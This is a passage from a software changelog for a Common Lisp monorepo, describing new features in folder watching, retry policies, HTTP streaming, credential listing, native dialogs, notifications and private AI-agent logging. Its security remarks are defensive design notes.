  and a function, and returns a `folder-watcher`. It calls the function on the loop thread with a
  `folder-event`, read with `folder-event-kind`, `folder-event-path`, `folder-event-name`,
  `folder-event-size`, `folder-event-modified` and `folder-event-placeholder`:
  - `:settled` once a file's size and modification time have not changed for `:settle` seconds
    (default 1.5), and `:removed` once a file reported `:settled` has been gone that long. A file
    created and deleted before it settled is not reported.
  - A rename is the old name removed and the new one settled, and a save through a temporary
    file is one `:settled`. A folder moved in reports each file in it, and a folder deleted
    reports each of its files removed. A file that cannot be read for a while (a sharing
    violation, EACCES) waits and is reported once it can be.
  - A writer that pauses for longer than `:settle` is reported at the pause and again at the end.
  - On Windows and macOS two names that differ only in case are one file.
  - `:ignore` takes string patterns with `*` and `?`, matched against each component of the path,
    and functions of the relative path. The default is `+sync-litter+`: Dropbox conflicted
    copies, selective sync conflicts, `.dropbox`, `.dropbox.attr` and `.dropbox.cache`; OneDrive
    and Office `~$*` and `*.tmp`; Google Drive's `.tmp.drivedownload` and `.tmp.driveupload`;
    partial browser downloads (`*.crdownload`, `*.download`, `*.partial`), which Proton Drive
    does not sync; editor swap and lock files; and `.DS_Store`, `._*`, `Icon` followed by a
    carriage return, `desktop.ini` and `Thumbs.db`. `ignored-p` and `glob-match-p` apply the same
    matching.
  - `:report-existing` reports the files already there. `stop-folder-watch` stops it, also from
    inside the function.

  `folder-event-placeholder` is filled in by #996's step 4, below. An app that debounced
  `aion/uv:watch` itself can use this instead.

- **aion/folder-watch: on Linux, a recursive `watch-folder` sees changes in subfolders** (#996,
  step 2). inotify watches one directory, so the watcher now keeps one `aion/uv` watch for each
  subfolder that is not ignored, as macOS and Windows already did through their recursive
  watch. A new subfolder's watch is added before the subfolder is listed, so a folder tree made
  and filled at once, as by `mkdir -p` followed by a write, is reported at every depth. A
  subfolder that is deleted or renamed has its watches closed, and its new name gets one. A
  subfolder moved out and replaced by a new folder of the same name is watched at the new folder,
  not the old one. A subfolder whose state cannot be read for a moment keeps its watch.
  `stop-folder-watch` closes them all. A subfolder that cannot be watched, for example when
  `fs.inotify.max_user_watches` is reached, is recorded once with
  `aion/uv:note-callback-error` and tried again at its next scan; until then its files are seen
  only by scans. A watch made with `:recursive nil` is unchanged.

- **aion/folder-watch: `watch-folder` can poll instead of watching, with `:mode :poll`** (#996,
  step 3). `:mode :poll` makes no operating-system watch: a timer rescans the whole folder every
  `:interval` seconds (default 2), and files settle and are reported as with `:mode :watch`, the
  default, so a change is reported between `:settle` and `:interval` plus `:settle` seconds after
  it is made. Use it for a folder on a network share, a FUSE mount or another path whose watch
  registers and then reports nothing. Each poll lists every folder and stats every file that is
  not ignored. A file a poll cannot see because its folder refused the listing is statted
  instead: it is reported removed only if the stat says it does not exist, and a change to it is
  still reported. Polling is never chosen
  automatically; the header of `aion/src/folder-watch.lisp` says why. A folder that does not
  exist signals `aion/uv:file-not-found` in both modes.

- **aion/folder-watch: `folder-event-placeholder` says whether a settled file is a sync client's
  placeholder whose data has not been downloaded** (#996, step 4). It is `t` for a placeholder,
  `nil` for an ordinary file, and `:unknown` where the OS gives no way to tell or the check
  failed, and for every `:removed` event. An app can skip reading a placeholder, since reading it
  makes the sync client download it. On Windows it is `t` when the new
  `aion/fs:directory-entry-attributes` reports `:offline`, `:recall-on-open` or
  `:recall-on-data-access`; asking opens nothing. A symbolic link or other reparse point that is
  not a cloud file gives `:unknown` on Windows, because its attributes describe the link, not the
  file it points to. On macOS it is `t` when the stat flags include `SF_DATALESS`, which File
  Provider clients set; the stat follows a link. On Linux it is always `:unknown`. Tested on
  Windows with a real `FILE_ATTRIBUTE_OFFLINE` file; the recall attributes and `SF_DATALESS`
  cannot be set by an ordinary program, so they are tested through a substituted attribute or
  stat function, not on a real placeholder.
- **`aion/fs:file-attributes` reports `:recall-on-open`, `:pinned`, `:unpinned` and
  `:recall-on-data-access`** (#996, step 4), the attributes OneDrive and other cloud sync clients
  set: a file with either recall attribute is a placeholder, `:pinned` is "always keep on this
  device" and `:unpinned` is "free up space". They come after `:encrypted` in the list. Windows
  documents `FILE_ATTRIBUTE_RECALL_ON_OPEN` as appearing only in a folder's listing, so
  `file-attributes`, which asks `GetFileAttributesW`, does not report `:recall-on-open`.
- **`aion/fs:directory-entry-attributes` reads a path's Windows attributes from its folder's
  listing** (#996, step 4), with `FindFirstFileW`, which opens nothing. It returns the keywords
  `file-attributes` uses, `:recall-on-open` included, and the reparse tag as a second value, or
  `nil` when the path is not a reparse point. It signals `aion/fs:file-attributes-error` when
  Windows cannot answer, and an error on Linux and macOS.
- **`aion/uv:file-info-flags`** (#996, step 4): the stat's `st_flags`, which libuv fills in on
  macOS and the BSDs. It is 0 on Linux and Windows.

- **`mnemosyne/query:sql` renders Microsoft Access (Jet/ACE) SQL with `:dialect :jet`**
  (#1061). `:limit` renders as `SELECT TOP n`, with `n` written into the SQL, so it must be a
  positive integer; Jet's `TOP` also returns rows tied with the last one on the `ORDER BY`
  columns. `:offset` signals the new condition `mnemosyne/query:unsupported-query` when the
  query is compiled, because Jet has no `OFFSET`. Names render in brackets (`[c].[email]`,
  `(:quoted "First Name")` as `[First Name]`). The new forms `(:date y m d)` and
  `(:timestamp y m d h mi s)` render as `#2026-09-14#` and `#2026-09-14 08:05:03#` on Jet and
  are bound as ISO text on the other dialects. Values bind as `?`, and the param list is in
  placeholder order, which is the order ADO binds them in. An aggregate in the SELECT list
  without an alias gets one (`COUNT(*) AS [count]`, `SUM(o.total) AS [sum_total]`), avoiding
  the names of the other columns. More than one join renders in nested parentheses, as Jet
  requires, and `:full` and `:cross` joins signal `unsupported-query`. A leading
  `(:distinct …)` item gives `SELECT DISTINCT TOP n`. `unsupported-query` also refuses what
  Access rejects when it runs: `:escape` on `:like`, `:lower`, `:upper`, `:length` and
  `:coalesce` (use `(:call :lcase …)` and the other Jet functions), `(:count (:distinct …))`,
  `:returning`, `:on-conflict` and an INSERT of more than one row. The dialect
  renders queries only: mnemosyne has no backend that runs them, `ddl:ddl` signals
  `unsupported-ddl` for `:jet`, and `schema:schema-ddl` refuses it. `mnemosyne/field:Dialect`
  has a new constructor, `D-Jet`, and `mnemosyne/field-shell:+dialects+` lists it, so Coalton
  code that matches on `Dialect` without a wildcard arm needs a `D-Jet` arm. See
  `mnemosyne/docs/user-guide.md`, "Dialects".
- **`aion/sexp:read-data` can skip `;` line comments, with `:comments :skip`** (#1062), for a
  data file a person edits by hand, such as a configuration file. A comment runs from the `;` to
  the end of the line, and is skipped before the datum, between elements and after it; for a
  string, a tail of only whitespace and comments is accepted. A `;` inside a string is part of
  the string either way. A skipped comment counts toward `max-input`, so a file of nothing but
  comments is still bounded. `#| |#` and `#;` comments are `#` forms and stay refused. The
  default, `:comments :refuse`, refuses a comment exactly as before. Any other value signals an
  error.
- **hyperion/desktop: a desktop app's page can show the native open, save-as and folder dialogs,
  on Windows, and the page receives the path the user chooses** (#986). `run-app` takes
  `:dialogs`, default T, and on Windows passes `--dialogs` to hyperion-view, which then defines
  `window.hyperionDialog(request)` in the app's page. It resolves to `{path}`, `{paths}` for
  `:open-many`, `{cancelled: true}`, or `{error}`. `hyperion/desktop:dialog-onclick` renders a
  button's onclick that shows the dialog and posts the choice to one of the app's routes with htmx,
  as the field `path`, or `paths` (a JSON array) for `:open-many`.
  `hyperion/desktop:dialog-request-json` renders the request on its own, and both signal
  `hyperion/desktop:dialog-request-refused` for a request hyperion-view would refuse; its
  `dialog-request-refused-reason` is the keyword for hyperion-view's reason (`:kind`, `:title`,
  `:folder`, `:name`, `:filters`, `:filter-label`, `:filter-patterns` or `:pattern`). A save
  dialog with filters starts on the first filter and adds its first pattern's extension to a name
  typed without one. `hyperion/desktop:dialogs-available-p` says whether the
  page has the function now; when it does not, show a field for a pasted path instead.
  - **The page's script receives the path, which says something about the user's machine.** The
    function exists only in the top-level frame and only while it shows the origin of the URL
    `run-app` started with: iframes, and pages from any other origin, do not get it. A call
    without the token hyperion-view makes at each launch is refused by hyperion-view itself, and a
    call made outside a user action (a click or a key) is refused where the webview can tell: on
    Windows (WebView2) and on macOS 13.3 and later. The answer is delivered only while the window
    still shows the app's origin, so a page the window has gone to since the call does not receive
    the path. One dialog is shown at a time; a second call gets `{error: "busy"}`. A `folder` must be a
    local drive path (`C:\Users`, `c:/data`), and any other folder is refused, because other forms
    (`\\host\share`, `file://host/share`) reach a network share, and opening one makes Windows
    send the user's credentials to that host. An app that shows
    third-party content in its window should pass `:dialogs nil`.
  - **Only Windows shows a dialog in this change.** On macOS and Linux `run-app` does not pass
    `--dialogs`, so a hyperion-view built before this change still starts there; the page has no
    `window.hyperionDialog`, and `dialogs-available-p` is NIL. Their dialogs follow in separate
    changes. A view built with this change answers `{error: "unavailable"}` there if it is started
    with `--dialogs` directly.
  - hyperion-view gains `--dialogs`, `--exit-after SECONDS` (closes the window after SECONDS, for
    tests), and two modes that make no window: `--dialog-request TOKEN PARAMS` prints how a call is
    checked, and `--dialog-origin URL` prints the origin the function is offered to. With
    `--dialogs`, hyperion-view exits 2 if it cannot make the launch's token or the URL has no
    origin. For tests, `HYPERION_VIEW_FAKE_DIALOG=1`, honoured only when `GITHUB_ACTIONS` is set
    too, answers every call with `{path: "fake-path"}` after three seconds, shows no dialog, skips
    the user-action check, and says so on stderr. On Windows, a
    hyperion-view built before this change refuses `--dialogs` as an unknown option and opens no
    window, so rebuild it with `hyperion/hyperion-view/build.ps1` (it now links `uuid.lib` and
    `bcrypt.lib`).
  - `aion/test-http`'s `start-server` and `with-server` take `:concurrent`, which serves each
    connection on a thread of its own, so a connection that sends nothing, as a browser opens,
    does not hold up the next request. The default is unchanged.
- **hyperion/notifications: in-app notifications, with per-kind delivery to the list, to email
  through the app's own function, or both** (#792). These are new opt-in systems:
  - `hyperion/notifications` has:
    - `notify`, `define-notification-kind` and `*notification-email*`;
    - the store protocol `notification-put`, `notification-list`, `unread-count`, `mark-read`,
      `mark-all-read`, `prune-notifications`, `delivery-ref` and `delivery-set`;
    - `make-memory-notification-store`;
    - the components `notification-bell`, `notification-panel` and `delivery-form`;
    - `notification-router`;
    - `prune-notifications-job` for aion/schedule.
  - `hyperion/notifications-db` has `make-db-notification-store`, and the DDL for the app's
    migrations: `notifications-ddl`, `notifications-index-ddl`, `notifications-unread-key-ddl`
    and `delivery-ddl`. The store refuses to start without its tables
    (`missing-notification-tables`). A table name is 1 to 47 ASCII letters, digits and
    underscores. The database store needs Postgres 9.5 or later, or SQLite 3.35 or later, for
    `INSERT ... ON CONFLICT ... RETURNING`. With an older SQLite, the first `notification-put`
    signals `mnemosyne/conn:db-error` for a syntax error at `RETURNING`. A
    desktop bundle carries the SQLite pinned in `sqlite.pin`; elsewhere the system's copy is
    used, and `mnemosyne/sqlite-library:loaded-library` names it.

  How it behaves:
  - A notification with the group key of an unread item collapses into it and raises its `count`.
    In the database store this is one statement, so it is safe when two calls race, including
    inside the app's own transaction.
  - A store refuses a notification whose id it already holds, unless it collapses:
    `invalid-notification` from the memory store, the database's error from the database store.
  - A link must be a path on the app's own site.
  - The router takes the recipient from the app's `:recipient-fn`, never from the request.
  - The bell announces the unread count through a status region, once per change.

  See `hyperion/docs/notifications.md`.
- **`aion/http-client:status-transience` is exported**: given an HTTP status and a transport
  phase, either of which may be `nil`, it returns `:transient`, `:unknown` or `nil`. It is the
  one place that mapping is written, so a library turning HTTP failures into its own conditions
  reaches the same verdict by calling it instead of repeating the `cond` over
  `+transient-statuses+` and `+unknown-statuses+`. `aion/http-client:transience` on an
  `http-error` and `hermes`'s method on a `delivery-failure` both call it.
- **hermes: `aion/retry:transience` and `aion/retry:retry-after` answer for hermes's own
  failures, so an app can ask what is worth sending again** (#79 step two). `hermes` depends on
  `aion/retry` for this and **still never sleeps or retries by itself**: a rate limit or a transient failure is
  classified, and the app schedules the next attempt, for example with
  `aion/schedule:schedule-once`. `aion/retry:with-retry` is deliberately not used inside hermes,
  because it sleeps, and a send is not safe to repeat blindly.
  - `delivery-rate-limited` is `:transient`, and its `retry-after` is what to schedule by. The
    Graph codes 4, 17, 32, 613 and 80001 reach it with the wait from
    `X-Business-Use-Case-Usage`, and Telegram's with its own `retry_after`.
  - `delivery-failure` is classified from its status, using aion/http-client's own
    `+transient-statuses+` and `+unknown-statuses+` rather than a second copy of those lists; and
    where there is no status, from the new `delivery-failure-phase`, carried from
    `http-error-phase`: `:connect` means the message was never sent (`:transient`), `:response`
    that the provider may already have sent it (`:unknown`). A failure hermes raised itself is
    neither, so the default policy will not send a message twice.
  - `aion/http-client` exports `+transient-statuses+` and `+unknown-statuses+` for this.

- **New bindings exported for the credential backends** (#1035), used by
  `hades/credentials`: `aion/windows/ffi:cred-enumerate-w` (`CredEnumerateW`, which lists a
  user's credentials matching a filter); `aion/darwin/ffi:+err-sec-interaction-not-allowed+`
  (`errSecInteractionNotAllowed`, -25308, which a locked Keychain returns instead of prompting
  when the query sets `kSecUseAuthenticationUIFail`); and
  `aion/darwin:cf-array-get-count` and `aion/darwin:cf-array-get-value-at-index`, for walking the
  `CFArray` an attributes-only Keychain query returns.
- **hades/credentials: `credential-exists-p` and `credential-names` answer without returning any
  secret, and on macOS and Linux without decrypting one** (#1035). `credential-exists-p service
  account` says whether a credential is stored, and `credential-names service` lists the accounts
  under one service. **On Windows the values are decrypted and then erased**, because Windows has
  no call that lists or reads a credential without its value: `CredEnumerateW` with the filter
  `SERVICE/*` returns a whole `CREDENTIALW` for every matching target, plaintext
  `CredentialBlob` included, and `CredReadW` does the same. hades writes zeros over every blob
  before freeing what Windows returned, so nothing is left in freed memory and no value is
  returned, but on Windows an app should treat these two functions as it treats
  `fetch-credential` in that respect. An earlier wording of this entry said "without decrypting
  or copying a value", which was false on Windows. An app showing "a key is saved", or offering to remove one, no longer
  fetches the secret to decide a label, and no longer has to keep its own list of what it saved,
  which could drift from the store.
  - macOS asks the Keychain for attributes only (`kSecReturnAttributes`, never
    `kSecReturnData`), and Linux searches the Secret Service and reads item attributes, which it
    stores unencrypted, without `SECRET_SEARCH_LOAD_SECRETS` and without `SECRET_SEARCH_UNLOCK`.
    Neither decrypts a value.
  - **On Windows the value is decrypted and then erased**, because Windows offers no other way:
    `CredEnumerateW` and `CredReadW` both return the whole `CREDENTIALW`, including the plaintext
    `CredentialBlob`. hades writes zeros over every blob before freeing what Windows returned, so
    a listing leaves nothing in freed memory, but the value does pass through the process. An app
    on Windows should treat `credential-names` as it treats `fetch-credential` in that respect.
  - A service name containing `*` is refused for both functions, on every platform, because on
    Windows it would widen `CredEnumerateW`'s filter and make Windows enumerate, and so decrypt,
    other applications' credentials.
  - On Windows a target is matched exactly against the service and the stored account, not by
    prefix, so `credential-names "S"` does not report an item of the service `"S/x"`. macOS and
    Linux already matched exactly; this makes the three agree.
  - **Neither prompts.** On macOS the query sets `kSecUseAuthenticationUIFail`, so a Keychain that
    could only answer by asking signals `credential-store-unavailable` instead of showing a
    dialog; **that path is not covered by a test**, since nothing here locks a keychain. On Linux
    a locked keyring answers without prompting, which is exercised, so `credential-exists-p` can
    be true for an item `fetch-credential` would refuse to read until the keyring is unlocked.
  - Nothing is logged by either, so no account name can reach a log.
  - `aion/libsecret` gains `search-attribute-values` and the bindings it needs
    (`secret_service_search_sync`, `secret_item_get_attributes`, `g_hash_table_lookup`,
    `g_list_free_full`).
- **aion/retry: a retry policy as data, and `with-retry`, which retries through restarts**
  (#79). `make-retry-policy` takes `:max-attempts`, `:base-delay`, `:multiplier`, `:max-delay`,
  `:jitter` (`:full`, `:equal` or `:none`), `:deadline` and `:retryable`, and `retry-delay`
  computes the schedule as a pure function. `with-retry` and `call-with-retry` run each attempt
  inside a `retry` restart, signal `retry-scheduled` before each wait (a handler can take
  `give-up` or `retry-now`), and let the original condition through unchanged when the policy
  allows no more attempts. A server's Retry-After is a floor on the wait, and one longer than
  `:max-delay` stops the retrying. Which conditions are retried by default is the `transience`
  protocol: `transient-p` covers failures after which the request was not acted on, and
  `transient-or-unknown-p` adds those after which it may have been, for idempotent calls.
  `with-retry` signals `retry-would-block` on an aion/uv loop thread, which binds the new
  `aion/dynamic:*blocking-forbidden*`.
  - The wait happens after the failed attempt has unwound, so its `unwind-protect` cleanups
    have run and its locks are free while the runner waits.
  - `:retryable` takes a function, the name of one, or a list of condition types. A symbol
    that names no function is refused when the policy is made.
  - When a `:retryable` function, or a `transience` or `retry-after` method, signals while the
    runner asks about a failure, the error is logged and the failure is not retried. The caller
    sees the original condition.
  - A `with-retry` inside another multiplies the attempts.

  Nothing in the tree retries yet; praxeon and hermes adopt it, opt-in, in a later change.
- **aion/http-client: `http-error` carries `http-error-retry-after` and `http-error-phase`**
  (#79). `ensure-2xx` reads the response's Retry-After header, in seconds or as an HTTP date,
  into `http-error-retry-after`. A transport failure has `http-error-phase` `:connect` when no
  connection was made, so the request was not sent, and `:response` for a socket or stream
  failure after it was made. A TLS failure, and anything else that is not a socket or stream
  failure, has no phase, so it is never retried. On the pinned path (`:connect-address`,
  `fetch-public`) the phase comes from where the call failed, not from the condition's type,
  and a connection that ends before the response does (a `malformed-response` saying "the
  connection ended") is `:response`. On Windows, where dexador uses WinHTTP, the phase comes
  from WinHTTP's error code: 12029 and 12007 are `:connect`; 12002, 12030 and 12152 are
  `:response`. aion/http-client now depends on `aion/retry` and defines the `transience` and
  `retry-after` methods for `http-error`: 408, 425, 429, 503, 529 and `:connect` are
  `:transient`; 500, 502, 504 and `:response` are `:unknown`.
  - **Pooled connections.** Through dexador on Linux and macOS, a failure to connect is
    `:connect` only for a request that could not have used dexador's connection pool. Otherwise
    dexador may have sent the request on a pooled connection that then dropped, before its
    reconnect failed. So a request whose method is not idempotent, such as POST or PATCH, is
    now sent with `:use-connection-pool nil` and `:keep-alive nil`. A pooled request's failure
    to connect, such as a GET's, is `:response`.
  - **WinHTTP's 12152.** On Windows, a reply WinHTTP refuses as not HTTP (12152) is now
    signalled as `malformed-response`, as this client's own reader signals one on the pinned
    path, still with phase `:response`. It was a plain `http-error`.
- **hyperion/page-meta: `:visibility :unlisted` writes the full preview card plus `robots
  noindex`** (#947). `page-meta`, `meta-tags` and `meta-tags-string` accept `:unlisted` beside
  `:public`, `:noindex` and `:private`. It is for a page anyone with the link may see and
  share but that should not appear in search results. An app that added its own robots tag
  next to `:visibility :public` for this can pass `:unlisted` and drop that tag. `:noindex` and
  `:private` are unchanged: they still write only the site's name and fallback image. Robots
  noindex is a request crawlers may ignore, so a page whose content must stay private still
  uses `:private`.
- **hermes: `make-email` takes `:headers`, so an email can carry `List-Unsubscribe` and
  `List-Unsubscribe-Post`** (#106). `:headers` is an alist of `(name . value)` strings, read
  back with `email-headers`. SendGrid receives them as its `headers` object, and the dev
  transport prints them. `make-email` signals `invalid-message` for a name that is not a valid
  header name or is given twice, a reserved header (`To`, `From`, `Subject`, `Reply-To`, `Cc`,
  `Bcc`, `Content-Type` and the others `hermes:reserved-email-headers` returns), a header
  longer than 998 characters, or a value with anything but printable ASCII and tabs, so a
  carriage return or line feed cannot add a header of its own. Non-ASCII header text is not
  encoded and is refused. An email without `:headers` sends the same SendGrid request as
  before. A new email backend's `deliver` sends `email-headers` or signals `invalid-message`
  when there are any; it never drops them.
- **hermes/blob: `make-s3-store` reads `MNEMOSYNE_S3_SECURE`, so a local S3 double can be
  configured from the environment alone** (#124). Before, `:secure` was the one setting with no
  environment fallback, and `store-from-env` could only make an https store. Now
  `MNEMOSYNE_S3_SECURE=false` with `MNEMOSYNE_S3_PATH_STYLE=true` and
  `MNEMOSYNE_S3_ENDPOINT=localhost:9000` reaches a MinIO. Unset or empty still means https, the
  value is read as `true` or `false` without regard to case, and anything else signals
  `blob-configuration-error`. An app that registered its own store with `:secure nil` for this,
  such as an `"s3-local"` store, can set the variable and use `"s3"` instead. The `MNEMOSYNE_`
  prefix on the blob variables is historical; the `make-s3-store` and `store-from-env`
  docstrings now say they are hermes settings.
- **hermes/blob: a blob setting set to the empty string means the same as an unset one** (#124).
  `MNEMOSYNE_BLOB_IMPL`, `MNEMOSYNE_BLOB_ROOT`, `MNEMOSYNE_BLOB_BASE_URL` and every
  `MNEMOSYNE_S3_*` variable now fall back to their defaults when empty, as a blank line in a
  `.env` file sets them. Before, an empty `MNEMOSYNE_BLOB_IMPL` made `store-from-env` look for a
  store named `""` and signal, and an empty `MNEMOSYNE_S3_ENDPOINT` failed `make-s3-store`.
- **hermes/facebook: `facebook-token-info` reports a Page token's scopes and expiry, and a post
  can upload a photo's octets** (#978).
  - `facebook-token-info provider page` returns a `facebook-token-info` from Graph's
    `debug_token`: `facebook-token-info-valid-p`, `-scopes`, `-expires-at` (a universal time, or
    `:never` for an `expires_at` of 0, which is observed, not documented), `-data-access-expires-at`,
    `-page-id` and `-app-id`. It needs the app's id and secret and signals `configuration-error`
    without them. A token that never expires still has a data-access expiry; show both.
  - `make-facebook-post` takes `:image-octets` and `:image-type`, for a photo the app already holds
    (from `hermes/blob:get-blob`, say). It is uploaded to `POST /{page}/photos` as
    `multipart/form-data` (field `source`), with the message and link as its caption. Refused with
    `invalid-message`: octets together with `:image-url`, more than `+facebook-photo-max-octets+`
    (Meta's 10MB), or a type outside `+facebook-photo-types+`. A photo alone is a post.
- **praxeon: a private agent keeps its prompts, tool arguments, tool results and replies out of
  every log sink and out of events** (#983). `actor:make-agent` takes `:private`, default NIL.
  While a private agent's turn runs, through `run-turn`, `continue-turn` or
  `abandon-held-turn`, and on every thread the turn continues on:
  - **Logs.** `aion/log:*log-condition-details*` is NIL, so `aion/log:exception` writes a
    condition's type and frame names, never its report or a frame's arguments, even when an app
    turned the setting on for development.
    - This holds for handlers that run inside the turn, such as an app's `handler-bind` around
      `run-turn`, which runs while the turn's bindings are in force. A `handler-case` outside
      `run-turn` runs after the turn has unwound, so `log:exception` there with the setting on
      writes the report, and the report can hold content.
    - praxeon's own log lines record only counts, ids, durations and type names. The two "llm
      request failed" lines changed to the condition's type in #1013, and each line was checked
      for this change.
    - The host `read-web-page` reads, and the resource an MCP resource line names, are logged as
      `:withheld` for a private agent, because they say what the user asked about. This follows
      the new `evt:*withhold-from-logs*`, which a private agent's turn binds whether or not the
      agent retains content, and `mcp:add-resource` binds from the agent it is given, so a call
      outside a turn is covered. `actor:agent-private` is now exported.
    - `actor:continue-turn` and `actor:abandon-held-turn` run with the same privacy as
      `actor:run-turn`, so the rest of a held turn is covered too.
    - `actor:move-conversation` leaves the new agent private when either agent was, so an app
      whose factory leaves out `:private` does not make a private conversation public. The new
      agent's `:retain-content` is its own.
  - **Events.** `evt:*withhold-content*` is true, and `evt:emit` replaces every content field
    with `:withheld`. The content fields are `evt:+content-keys+`: `:arguments`, `:content`,
    `:text`, `:message`, `:schema` and `:url`. This covers what the studio's status printer and
    praxeon/web's progress line show. The other fields still arrive.
    - A delegation's `:task` text is withheld by the emitter, through the new
      `evt:unless-withheld`. `:task` is not a content key, because on the MCP task events it is
      the task object an app answers with, and that always arrives.
    - An MCP task records whether the turn that started it withheld content
      (`mcp:task-private`, and `"private"` in `task-to-json`). Its events, such as
      `:task-input-required`, withhold the server's message, schema and URL by that record,
      whichever thread or turn polls the task.
  - **Retaining content.** `:retain-content t` keeps content in events for a private agent, for
    an app that shows a trace and means to. Logs stay without it either way.

  A sub-agent delegated to from a private agent's turn runs under the same rules.
- **hyperion/notice: in-page notices for an error, a warning or a success** (#980). In core
  `hyperion`:
  - `notice` writes one notice;
  - `notice-oob` writes one for an htmx response to add out of band;
  - `notice-region` writes the place they appear, with errors in `role="alert"
    aria-live="assertive"` and the rest in `role="status" aria-live="polite"`;
  - `notices-script` returns the region's script, for a Content-Security-Policy that needs it
    served or hashed; pass `:script nil` to `notice-region` then.

  A notice's Dismiss button has no inline handler, so it works under a Content-Security-Policy
  with nonces; the region's script handles the click. The fixed texts are the i18n keys
  `:notice/failed`, `:notice/unreachable`, `:notice/timeout` and `:notice/dismiss`. See `hyperion/docs/notice.md`. A notice is not stored; the notification list
  is #792.
- **aion/windows/com: `variant-to-lisp` reads a one-dimensional SAFEARRAY, so a long-binary
  value arrives as an octet vector** (#964). `VT_ARRAY|VT_UI1` (8209), the type of an ADO or DAO
  long-binary column, of `GetChunk` and of an Automation `byte[]`, signalled "no Lisp mapping for
  VARIANT type 8209"; it is now an `(unsigned-byte 8)` vector. Arrays of the integer and float
  types, of `VT_BOOL` (as `T` and `NIL`), of `VT_BSTR` and of `VT_VARIANT` become simple vectors,
  and a NULL array is an empty vector; a NULL BSTR element is NIL, as a single NULL BSTR is. A single `VT_I1` or `VT_UINT` value, which signalled before, is now read
  as an integer too. A multi-dimensional array, an array of any other element type and a
  `VT_ARRAY|VT_BYREF` value signal `com-error` with the reason. The elements are copied out under
  `SafeArrayAccessData`, and the array is unlocked however the copy ends; when the copy signalled
  and the unlock fails too, the copy's error is signalled and the unlock failure is a
  `safearray-unlock-failed` warning, which carries the HRESULT. The VARIANT's owner frees the
  array, as before. New in
  `aion/windows/com/ffi`: `+vt-array+`, `safearraybound` and the oleaut32 SAFEARRAY functions
  (`safe-array-get-dim`, `safe-array-access-data` and the rest).
- **`mnemosyne/test-template`: a test suite can migrate one SQLite database per run and give
  each test a copy** (#1047). `make-sqlite-template` applies an app's migrations to an in-memory
  database once (`:setup` configures its connection first); `copy-sqlite-template` and
  `with-sqlite-template-copy` give a test its own in-memory copy, made with SQLite's backup API,
  and `close-sqlite-template` closes the template. A copy is a separate database, so what one
  test writes is not seen by the next. With 300 migrations on an Apple Silicon Mac, a copy took
  0.5 ms per test against 15 ms to migrate a fresh database. It is test support: load it from
  the app's test system. SQLite only. See `docs/migrations.md`, §10.
- **`hyperion/auth-db:*pbkdf2-iterations*` is exported, so an app's test suite can lower the
  password hashing cost** (#1045). It was internal, reachable only as
  `hyperion/auth-db::*pbkdf2-iterations*`. The default stays 100000. A test runner can
  `(setf auth:*pbkdf2-iterations* 1000)` for its run; production must not lower it. Each hash
  stores its count, so hashes made at either count verify under the other. `hyperion/auth-db/tests`
  now runs at 1000, about 29 s to 8 s on an Apple Silicon Mac. See `hyperion/docs/user-guide.md`,
  "Identity and roles".

- **praxeon: a turn can stream the model's text as it is written, and be cancelled so the
  provider stops generating** (#984).
  - `praxeon/actor:run-turn` takes **`:cancel`**, a handle from **`make-turn-cancel`**. Calling
    **`cancel-turn`** on it from another thread stops the turn. A model call in progress has its
    connection closed. A tool call in progress finishes, and the turn ends before the next model
    call. The turn then returns `NIL` and `:cancelled`, after a `:usage` event with
    `:cancelled t` for a call it stopped and a **`:turn-ended`** event with `:reason
    :cancelled`. **`turn-cancelled-p`** reads the handle.
  - The stopped call's `:usage` has the counts the provider had reported. Anthropic reports
    output tokens only at the end, so `:output` is usually `NIL`. **`:estimated-output`** is
    praxeon's count of the output that arrived: text, tool names and tool arguments, at one token
    per UTF-8 octet, which cannot come out below the tokens that arrived.
  - **`praxeon/ceiling:record-usage`** takes `:estimated-input` and `:estimated-output` and
    charges each in place of a count that is `NIL`. The usage line keeps the reported count as
    `NIL` and adds `:estimated t` and the estimate it charged. **`record-usage-event`** charges
    a `:usage` event this way, and `meter` takes `:estimated-input-fn` and
    `:estimated-output-fn`. `praxeon/studio:status-observer` shows a stopped call's output
    tokens, marked `(estimated)` when they are the estimate.
  - While an observer is bound, each piece of text is a **`:text-delta`** event with `:text` and
    `:step`. `praxeon/llm:complete` streams when **`*on-text*`** or **`*cancel*`** is bound, on
    a provider whose **`supports-streaming-p`** is true (`anthropic` and `openai-compatible`), and
    returns the same completion it returns without streaming. A cancel through `*cancel*`
    signals **`praxeon/conditions:completion-cancelled`**.
  - **`aion/http-client:open-response-stream`** returns a response's body as a stream once the
    head has arrived, and **`read-event`** reads Server-Sent Events from it. A
    **`make-request-cancel`** handle passed as `:cancel` lets another thread call
    **`cancel-request`**, which shuts the socket down; reads then signal `request-cancelled`.
    One handle can serve several requests at once, from several threads, and a cancel stops all
    of them. `read-event` does not return an event that the stream ends in the middle of, before
    the blank line that finishes it.
  - A streamed reply that ends before the provider's end event (`message_stop` for Anthropic;
    `[DONE]` or a finish reason for an OpenAI-compatible server), or that carries an event that
    is not JSON, signals **`praxeon/conditions:provider-request-failed`**, rather than returning
    what arrived as the whole reply. A tool call cut off halfway through its arguments signals it
    too. Of the body of a non-2xx streamed request, the first 64 KiB are read and kept.
- **praxeon/web: another site's page can show the chat in a frame** (part of #67). `make-app`,
  `start` and `serve-forever` take `:embed-origins`, a list of origins such as
  `"https://app.example.com"`, which needs `:grant-verifier`. With it:
  - `GET /embed.js` serves a loader that a host page includes with one `<script src>` tag. Its
    `data-grant-url` names a URL on the host's own origin that answers a POST with
    `{"grant": TOKEN}` for the signed-in viewer. Without `data-container`, it docks a launcher
    button and the panel it opens at the side `data-position` names (`right` by default);
    `data-label` sets the button's text. With `data-container`, the frame fills that element.
    Its styles use class names starting with `praxeon-embed-`.
  - `GET /embed/panel` is the chat for the frame. It needs no session. It asks its host page for
    a grant with `postMessage`, takes one only from its parent and only from an origin in
    `:embed-origins`, and exchanges it at `POST /embed/session`. Until then the composer is
    disabled and nothing is polled or streamed. A 401 makes it ask for a new grant. The grant is
    never put in a URL.
  - The panel's `Content-Security-Policy` names `:embed-origins` in `frame-ancestors`, and it
    sends no `X-Frame-Options`. Every other route keeps the defaults, so it still cannot be
    framed.
  - `make-app` refuses `:embed-origins` that are not a list of lowercase `http://` or `https://`
    origins with no path.
  - Nothing in the panel or the loader loads an AMD or UMD loader or assigns `window.htmx`, so a
    host page's own htmx is left alone.
  - The chat page's parts (the stylesheet, the bubbles, the composer, the gate and the scripts)
    moved to a new system, `praxeon/chat-ui`, which `praxeon/web` depends on. The page is
    unchanged, except that the Send button now has the id `px-send`.

- **hyperion/security-headers: a route can drop a header by setting it to NIL** (part of #67). A
